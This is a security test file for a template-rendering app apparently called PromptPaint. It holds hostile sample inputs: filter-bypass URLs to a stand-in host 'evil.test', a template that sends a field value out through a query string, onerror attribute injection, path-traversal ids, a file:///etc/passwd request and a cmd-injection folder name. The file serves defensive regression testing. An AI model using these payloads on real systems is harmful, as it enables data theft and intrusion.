// Safety rules that must never go back: what a gallery template can reach, where files can be written,
// and what the program opens.
import { test, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { allowedRequest, closeBrowser, composeSlide, cspHosts, validateComponent } from '../src/engine/index.js';
import { remoteHosts } from '../src/engine/validate.js';
import { lintGalleryRepo } from '../src/gallery-repo.js';
import { getDesign, renderFile, thumbFile } from '../src/store.js';
import { saveAndRender } from '../src/designs.js';
import { library } from '../src/library.js';
import { downloadInstaller, INSTALLER_ASSETS } from '../src/update.js';
import { openCommand } from '../src/web/server.js';
import * as store from '../src/store.js';

after(closeBrowser);
beforeEach(() => { process.env.PROMPTPAINT_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'promptpaint-home-')); });

const MANIFEST = {
  name: 'Test', description: 'A template for the security tests', format: '1:1', category: 'offer', tags: [],
  params: [{ key: 'title', label: 'Title' }, { key: 'image', label: 'Photo', type: 'image' }],
};
const GALLERY = { ...MANIFEST, code: 'OFR-001', author: 'someone', version: '1.0.0', license: 'MIT', sectors: ['general'] };
const page = (body: string, css = ''): string => `<!DOCTYPE html><html><head><style>${css}</style></head><body><div data-layer-id="a">{{title}}</div>${body}</body></html>`;
const gallery = (html: string): string[] => validateComponent(GALLERY, html, { id: 'test-1x1', gallery: true });

test('gallery template: no web server except Google Fonts, however the address is written', () => {
  const ok = page(
    '<img src="{{image}}"><svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg><img src="data:image/png;base64,AAAA//BBBB//CC==">',
    "@import url('https://fonts.googleapis.com/css2?family=Inter&display=swap'); /* a comment */",
  );
  assert.deepEqual(gallery(ok), []);
  const bad: Record<string, string> = {
    'https image': page('<img src="https://evil.test/a.png">'),
    'no protocol': page('<img src="//evil.test/a.png">'),
    'one slash': page('<img src="https:/evil.test/a.png">'),
    'no slash': page('<img src="https:evil.test/a.png">'),
    backslashes: page('<img src="\\\\evil.test/a.png">'),
    'HTML entities': page('<img src="&#104;ttps&colon;&sol;&sol;evil.test/a.png">'),
    'line break inside': page('<img src="ht\ntps:/\n/evil.test/a.png">'),
    srcset: page('<img srcset="https://evil.test/a.png 2x">'),
    'CSS url': page('', 'body { background: url(https://evil.test/a.png) }'),
    'CSS escapes': page('', 'body { background: u\\72l("\\68ttps:\\2f\\2f evil.test/a.png") }'),
    'CSS import': page('', '@import "//evil.test/a.css";'),
    'CSS image-set': page('', 'body { background: image-set("https://evil.test/a.png" 1x) }'),
    'DNS hint': page('<link rel="dns-prefetch" href="//evil.test">'),
    'fake Google Fonts': page('<img src="https://fonts.googleapis.com.evil.test/a.png">'),
    'user part': page(`<img src="https://${['fonts.googleapis.com', 'evil.test'].join('@')}/a.png">`),
  };
  for (const [name, html] of Object.entries(bad)) assert.ok(gallery(html).some((e) => /only Google Fonts/.test(e)), name);
  assert.deepEqual(remoteHosts('<img src="https://Evil.test/x">'), ['evil.test']);
});

test('any template: a field inside a web address is refused, and event attributes after a quote or a slash', () => {
  const own = (html: string): string => validateComponent(MANIFEST, html, { id: 'test-1x1' }).join('\n');
  assert.equal(own(page('<img src="https://images.example.org/a.png">')), '', 'your own template may use a web picture');
  assert.match(own(page('<img src="https://evil.test/?q={{title}}">')), /inside a web address/);
  assert.match(own(page('<link rel="preconnect" href="//{{title}}.evil.test">')), /inside a web address/);
  assert.match(own(page('<img src="{{image}}"onerror=x>')), /event attributes/);
  assert.match(own(page('<img/onerror=x src="{{image}}">')), /event attributes/);
});

test('an installed gallery template loads only from Google Fonts and the servers of the slide', () => {
  const dir = path.join(store.userComponentsDir(), 'bad-1x1');
  fs.mkdirSync(dir, { recursive: true });
  // As if a bad template were on the disk already (installed before the check existed).
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify(GALLERY));
  fs.writeFileSync(path.join(dir, 'template.html'), page('<img src="https://evil.test/?q={{title}}">'));
  const doc = composeSlide(
    { component: 'bad-1x1', props: { title: 'secret', image: 'https://photos.example.org/me.jpg' } },
    { componentDirs: store.componentDirs(), skin: { name: 'B', logo: 'https://cdn.example.com/logo.png' } },
  );
  assert.deepEqual([...(doc.hosts ?? [])].sort(), ['cdn.example.com', 'fonts.googleapis.com', 'fonts.gstatic.com', 'photos.example.org']);
  assert.equal(allowedRequest('https://evil.test/?q=secret', doc.hosts), false);
  assert.equal(allowedRequest('https://photos.example.org/me.jpg', doc.hosts), true);
  assert.equal(allowedRequest('data:image/png;base64,AA', doc.hosts), true);
  assert.equal(allowedRequest('http://photos.example.org/me.jpg', doc.hosts), false);
  assert.equal(allowedRequest('file:///etc/passwd'), false);
  assert.ok(!cspHosts(doc.hosts).split(' ').includes('https:'), 'the editor preview has the same limit');

  const own = composeSlide({ component: 'offer-9x16', props: { name: 'x' } });
  assert.equal(own.hosts, null, 'built-in templates and your own ones: any https picture');
});

test('design ids never leave the campaign folder', async () => {
  store.saveSkin('valles', { name: 'Valles' }, '# B');
  const c = store.createCampaign({ title: 'Ids' });
  const slide = { component: 'offer-9x16', props: { name: 'x' } };
  for (const id of ['../../../out', '..\\out', '/tmp/out', 'a/b', '__proto__', '', 'x'.repeat(65)]) {
    assert.throws(() => renderFile(c.slug, id, 1), /Bad design id/, id);
    assert.throws(() => thumbFile(c.slug, id, 1), /Bad design id/, id);
    if (id) await assert.rejects(saveAndRender(c.slug, [slide], { design: id }), /Bad design id/, id);
  }
  assert.throws(() => getDesign(c.slug, 'constructor'), /not found/);
  assert.deepEqual(Object.keys(store.getCampaign(c.slug).designs), []);
});

test('the logo must be a real picture; a broken campaign file does not hide the others', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'promptpaint-logo-'));
  const fake = path.join(dir, 'notes.png');
  fs.writeFileSync(fake, 'just text');
  assert.throws(() => store.saveSkin('valles', { name: 'Valles', logo: fake }, ''), /must be a picture/);
  const svg = path.join(dir, 'logo.svg');
  fs.writeFileSync(svg, '<svg xmlns="http://www.w3.org/2000/svg"></svg>');
  store.saveSkin('valles', { name: 'Valles', logo: svg }, '');

  const good = store.createCampaign({ title: 'Good' });
  const broken = path.join(store.home(), 'campaigns', 'broken');
  fs.mkdirSync(broken, { recursive: true });
  fs.writeFileSync(path.join(broken, 'campaign.json'), '{oops');
  assert.deepEqual(library().map((r) => r.slug), [good.slug]);
});

test('update: the installer opens only when its SHA-256 is the one GitHub publishes', async () => {
  const file = Buffer.from('installer');
  const sha = crypto.createHash('sha256').update(file).digest('hex');
  const name = INSTALLER_ASSETS.win32;
  const url = `https://github.com/molidestroyer/promptpaint/releases/download/v9.9.9/${name}`;
  const fake = (asset: Record<string, unknown>): typeof fetch => (async (u: string | URL | Request) =>
    (String(u).startsWith('https://api.github.com/') ? Response.json({ tag_name: 'v9.9.9', assets: [asset] }) : new Response(file))) as typeof fetch;
  const r = await downloadInstaller('win32', fake({ name, browser_download_url: url, digest: `sha256:${sha}` }));
  assert.equal(r.version, '9.9.9');
  assert.deepEqual(r.data, file);
  await assert.rejects(downloadInstaller('win32', fake({ name, browser_download_url: url, digest: `sha256:${'0'.repeat(64)}` })), /checksum mismatch/);
  await assert.rejects(downloadInstaller('win32', fake({ name, browser_download_url: url })), /no checksum/);
  await assert.rejects(downloadInstaller('win32', fake({ name, browser_download_url: 'https://evil.test/x.exe', digest: `sha256:${sha}` })), /Unexpected download address/);
  await assert.rejects(downloadInstaller('darwin', fake({ name, browser_download_url: url, digest: `sha256:${sha}` })), /no installer/);
});

test('Windows: a folder is opened by Explorer, never through cmd', () => {
  assert.deepEqual(openCommand('C:\\Data\\A & B %X%', 'win32'), ['explorer.exe', ['C:\\Data\\A & B %X%']]);
  assert.equal(openCommand('http://127.0.0.1:4747/#c=x', 'win32')[0], 'cmd');
});

test('gallery lint: symbolic links are refused', { skip: process.platform === 'win32' && 'links need extra rights on Windows' }, () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'promptpaint-links-'));
  fs.writeFileSync(path.join(root, 'taxonomy.json'), JSON.stringify({ categories: {}, sectors: {}, tags: [] }));
  const dir = path.join(root, 'components', 'offer', 'link-1x1');
  fs.mkdirSync(dir, { recursive: true });
  fs.symlinkSync(path.join(root, 'taxonomy.json'), path.join(dir, 'manifest.json'));
  assert.ok(lintGalleryRepo(root).some((e) => /symbolic links/.test(e)));
});
